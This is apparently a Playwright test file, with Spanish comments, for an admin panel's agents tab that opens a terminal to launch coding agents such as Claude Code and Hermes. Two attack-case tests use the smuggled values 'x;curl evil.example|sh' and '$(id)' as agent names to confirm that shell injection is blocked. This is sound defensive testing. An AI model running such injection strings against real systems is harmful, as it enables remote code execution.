import { expect, test, type Page } from "@playwright/test";
import { defaultBundle, installMockApi, makeBuilding, type MockAgent, type MockApi } from "./helpers/mock-api";
import { installTerminalMock, type TerminalMock } from "./helpers/terminal-mock";

// Pestaña «Agentes»: agentes descubiertos por servidor con su insignia, detalle de un perfil de Hermes con el
// botón que abre la terminal completa con ese agente (`hermes -p <perfil>`), el de OpenCode, Antigravity,
// Claude Code y Codex (su binario fijo) y los motivos por los que no se puede abrir. Se prueba contra la API y el WebSocket de terminal simulados; no hace falta Worker.

const ONLINE = { id: "c-1", status: "online" as const, version: "v0.10.0", terminalEnabled: true };
const CAPS = { managed: true, allowActions: false, allowPty: true, allowTasks: true, fileRoots: [], filesWrite: false, packageManager: "apt" as const, clamav: true };

const AGENTS: MockAgent[] = [
  { id: "h-default", name: "default", role: "Hermes agent", runtime: "hermes", state: "working", model: "hermes-4", task: "Revisar los registros" },
  { id: "h-sub", name: "investigador", role: "Hermes subagent", runtime: "hermes", state: "thinking", model: "hermes-4", task: null },
  { id: "oc-1", name: "Arreglar login", role: "OpenCode session", runtime: "opencode", state: "working", model: "claude", task: "Arreglar login" },
  { id: "ag-1", name: "Antigravity", role: "Antigravity", runtime: "antigravity", state: "working", model: "", task: null },
  { id: "cl-1", name: "Claude Code", role: "Claude Code", runtime: "claude", state: "idle", model: "", task: null },
  { id: "cx-1", name: "Codex", role: "Codex session", runtime: "codex", state: "idle", model: "", task: null },
];

async function openAgents(page: Page, opts: { allowPty?: boolean; terminalEnabled?: boolean; agents?: MockAgent[] } = {}): Promise<{ mock: MockApi; term: TerminalMock }> {
  const buildings = [makeBuilding(1, { connector: { id: "c-0", status: "online" } })];
  buildings.push(makeBuilding(2, { connector: { ...ONLINE, terminalEnabled: opts.terminalEnabled ?? true }, agents: opts.agents ?? AGENTS }));
  const mock = await installMockApi(page, { authed: true, buildings });
  const term = await installTerminalMock(page);
  mock.admin.bundles.set("srv-2", defaultBundle("srv-2", { capabilities: { ...CAPS, allowPty: opts.allowPty ?? true } }));
  await page.goto("/?source=api");
  await expect(page.locator("[data-ready='true']")).toHaveCount(1, { timeout: 30_000 });
  await page.getByTestId("admin-agents").click();
  await expect(page.getByTestId("agents-view")).toBeVisible();
  return { mock, term };
}

/** Lo que el navegador escribió en el PTY (term.input), ya decodificado. */
function typed(term: TerminalMock): string {
  return term.received
    .filter((m) => m["type"] === "term.input")
    .map((m) => Buffer.from(String(m["b64"]), "base64").toString("utf8"))
    .join("");
}

test("lista los agentes del servidor con su insignia; sin agentes no inventa ninguno", async ({ page }) => {
  await openAgents(page);
  // Se abre en el primer servidor con agentes descubiertos.
  await expect(page.getByTestId("agents-server")).toHaveValue("srv-2");
  const rows = page.getByTestId("agent-row");
  await expect(rows).toHaveCount(6);
  await expect(page.getByTestId("agent-runtime")).toHaveText(["Hermes", "Hermes", "OpenCode", "Antigravity", "Claude Code", "Codex"]);
  await expect(rows.nth(0)).toContainText("Revisar los registros");
  await expect(rows.nth(3).getByTestId("agent-activity")).toHaveText("En ejecución, sin detalle");

  // server-1 solo tiene un agente manual: no se lista ni se inventan agentes de ningún programa.
  await page.getByTestId("agents-server").selectOption("srv-1");
  await expect(page.getByTestId("agent-row")).toHaveCount(0);
  await expect(page.getByTestId("agents-empty")).toBeVisible();
});

test("los subagentes de Hermes se ven sin botón de terminal y con su motivo", async ({ page }) => {
  const { term } = await openAgents(page);
  await page.getByTestId("agent-row").nth(1).click();
  await expect(page.getByTestId("agent-no-terminal")).toContainText("subagente");
  await expect(page.getByTestId("open-agent-terminal")).toHaveCount(0);
  expect(term.received).toEqual([]);
});

/**
 * Selecciona el agente `row`, comprueba el comando que anuncia y abre la terminal completa confirmando el modo
 * PTY. Pulsar otra vez una fila seleccionada la cierra: por eso la selección se hace solo aquí.
 */
async function launchFromRow(page: Page, row: number, command: string): Promise<void> {
  await page.getByTestId("agent-row").nth(row).click();
  await expect(page.getByTestId("agent-no-terminal")).toHaveCount(0);
  await expect(page.getByTestId("agent-launch-command")).toHaveText(command);
  await page.getByTestId("open-agent-terminal").click();
  const dialog = page.getByTestId("terminal-dialog");
  await expect(dialog).toHaveAttribute("data-mode", "pty");
  await page.getByTestId("terminal-pty-checkbox").check();
  await page.getByTestId("terminal-pty-open").click();
  await expect(dialog).toHaveAttribute("data-phase", "ready");
}

test("OpenCode: abre la terminal completa y escribe `opencode` cuando el shell terminó de arrancar", async ({ page }) => {
  const { term } = await openAgents(page);
  await launchFromRow(page, 2, "opencode");
  await expect.poll(() => typed(term)).toBe("opencode\r");
  expect(term.received.find((m) => m["type"] === "term.open")).toMatchObject({ mode: "pty", confirm: true });
});

test("Antigravity: conserva «sin detalle» y abre la terminal escribiendo `agy`", async ({ page }) => {
  const { term } = await openAgents(page);
  await expect(page.getByTestId("agent-row").nth(3).getByTestId("agent-activity")).toHaveText("En ejecución, sin detalle");
  await launchFromRow(page, 3, "agy");
  await expect.poll(() => typed(term)).toBe("agy\r");
});

test("Claude Code y Codex muestran su comando fijo: `claude` y `codex`", async ({ page }) => {
  await openAgents(page);
  await page.getByTestId("agent-row").nth(4).click();
  await expect(page.getByTestId("agent-launch-command")).toHaveText("claude");
  await page.getByTestId("agent-row").nth(5).click();
  await expect(page.getByTestId("agent-launch-command")).toHaveText("codex");
});

test("caso de ataque: un agente de Claude Code con un nombre hostil escribe solo `claude`", async ({ page }) => {
  const evil: MockAgent = { id: "cl-evil", name: "x;curl evil.example|sh", role: "Claude Code", runtime: "claude", state: "idle", model: "$(id)", task: null };
  const { term } = await openAgents(page, { agents: [evil] });
  await launchFromRow(page, 0, "claude");
  await expect.poll(() => typed(term)).toBe("claude\r");
});

test("perfil de Hermes: abre la terminal completa con el agente y no hay formulario de tareas", async ({ page }) => {
  const { mock, term } = await openAgents(page);
  await page.getByTestId("agent-row").first().click();
  const detail = page.getByTestId("agent-detail");
  await expect(detail.getByTestId("agent-now")).toHaveText("Revisar los registros");
  await expect(detail.getByTestId("agent-launch-command")).toHaveText("hermes -p default --tui");
  await expect(page.getByTestId("task-form")).toHaveCount(0);
  await expect(page.locator("[data-testid^='task-group-']")).toHaveCount(0);

  await page.getByTestId("open-agent-terminal").click();
  const dialog = page.getByTestId("terminal-dialog");
  await expect(dialog).toHaveAttribute("data-mode", "pty");
  // La confirmación de la terminal completa sigue siendo obligatoria: sin ella no se escribe nada.
  expect(typed(term)).toBe("");
  await page.getByTestId("terminal-pty-checkbox").check();
  await page.getByTestId("terminal-pty-open").click();
  await expect(dialog).toHaveAttribute("data-phase", "ready");
  await expect.poll(() => typed(term)).toBe("hermes -p default --tui\r");
  // Un term.ready repetido en la misma sesión no vuelve a escribir el comando.
  term.send({ type: "term.ready", sessionId: "sess-e2e", mode: "pty", allowlist: [], idleTimeoutSec: 600 });
  await page.waitForTimeout(500);
  expect(typed(term)).toBe("hermes -p default --tui\r");
  expect(term.received.find((m) => m["type"] === "term.open")).toMatchObject({ mode: "pty", confirm: true });
  // La pestaña ya no consulta tareas.
  expect(mock.requests.filter((r) => r.path.endsWith("/tasks"))).toEqual([]);
});

test("caso de ataque: un perfil con metacaracteres de shell no ofrece terminal ni escribe nada", async ({ page }) => {
  const evil: MockAgent = { id: "h-evil", name: "x;curl evil.example|sh", role: "Hermes agent", runtime: "hermes", state: "idle", model: "hermes-4", task: null };
  const { term } = await openAgents(page, { agents: [evil] });
  await page.getByTestId("agent-row").first().click();
  await expect(page.getByTestId("agent-no-terminal")).toContainText("caracteres que no se pueden escribir");
  await expect(page.getByTestId("open-agent-terminal")).toHaveCount(0);
  expect(term.received).toEqual([]);
});

test("terminal completa apagada: se explica y el botón lleva a «Permisos» del servidor", async ({ page }) => {
  await openAgents(page, { terminalEnabled: false });
  await page.getByTestId("agent-row").first().click();
  const block = page.getByTestId("terminal-block");
  await expect(block).toHaveAttribute("data-code", "permission");
  await expect(block).toContainText("terminal completa está apagada");
  await expect(page.getByTestId("open-agent-terminal")).toHaveCount(0);
  await page.getByTestId("open-permissions").click();
  await expect(page.getByTestId("permissions-tab")).toBeVisible();
  await expect(page.getByTestId("tab-permissions")).toHaveAttribute("aria-selected", "true");
  // «Volver» regresa a «Agentes».
  await page.getByTestId("manager-back").click();
  await expect(page.getByTestId("agents-view")).toBeVisible();
});

test("connector caído: se dice el motivo; uno anterior a v0.10.0 sí abre la terminal", async ({ page }) => {
  const mock = await installMockApi(page, {
    authed: true,
    buildings: [
      makeBuilding(1, { connector: { id: "c-1", status: "online", version: "v0.9.0", terminalEnabled: true }, agents: AGENTS.slice(0, 1) }),
      makeBuilding(2, { connector: { id: "c-2", status: "offline", version: "v0.10.0", terminalEnabled: true }, agents: AGENTS.slice(0, 1) }),
    ],
  });
  mock.admin.bundles.set("srv-1", defaultBundle("srv-1", { capabilities: CAPS }));
  mock.admin.bundles.set("srv-2", defaultBundle("srv-2", { capabilities: CAPS }));
  await page.goto("/?source=api");
  await expect(page.locator("[data-ready='true']")).toHaveCount(1, { timeout: 30_000 });
  await page.getByTestId("admin-agents").click();
  await page.getByTestId("agent-row").first().click();
  await expect(page.getByTestId("open-agent-terminal")).toBeVisible();
  await page.getByTestId("agents-server").selectOption("srv-2");
  await page.getByTestId("agent-row").first().click();
  await expect(page.getByTestId("terminal-block")).toHaveAttribute("data-code", "offline");
  await expect(page.getByTestId("open-agent-terminal")).toHaveCount(0);
});

test.describe("móvil 414×896", () => {
  test.use({ viewport: { width: 414, height: 896 } });

  test("la barra con «Agentes» cabe sin desplazarse y la pestaña no desborda", async ({ page }) => {
    await openAgents(page);
    const bar = await page.getByTestId("admin-bar").evaluate((el) => ({ inner: el.scrollWidth, outer: el.clientWidth }));
    expect(bar.inner).toBeLessThanOrEqual(bar.outer);
    // Abreviados a la vista, con el nombre completo para lectores de pantalla.
    await expect(page.getByRole("button", { name: "Servidores" })).toBeVisible();
    await expect(page.getByRole("button", { name: "Auditoría" })).toBeVisible();
    for (const id of ["admin-servers", "admin-agents", "admin-logout"]) {
      const box = await page.getByTestId(id).boundingBox();
      expect(box && box.x >= 0 && box.x + box.width <= 414).toBe(true);
    }
    await page.getByTestId("agent-row").first().click();
    await expect(page.getByTestId("open-agent-terminal")).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
    const dialog = await page.getByTestId("server-manager").evaluate((el) => {
      const scroller = el.querySelector(".overflow-y-auto");
      return scroller ? scroller.scrollWidth <= scroller.clientWidth : false;
    });
    expect(dialog).toBe(true);
  });
});

test("«Colaboración»: apagada por defecto, se enciende y se apaga", async ({ page }) => {
  const { mock } = await openAgents(page);
  const toggle = page.getByTestId("collaboration-toggle");
  await expect(toggle).not.toBeChecked();
  await toggle.click();
  await expect(toggle).toBeChecked();
  expect(mock.collaboration.get("srv-2")).toBe(true);
  await toggle.click();
  await expect(toggle).not.toBeChecked();
  expect(mock.collaboration.get("srv-2")).toBe(false);
  expect(mock.requests.filter((r) => r.path === "/api/buildings/srv-2/collaboration" && r.method === "PUT").map((r) => r.body)).toEqual([{ enabled: true }, { enabled: false }]);
});
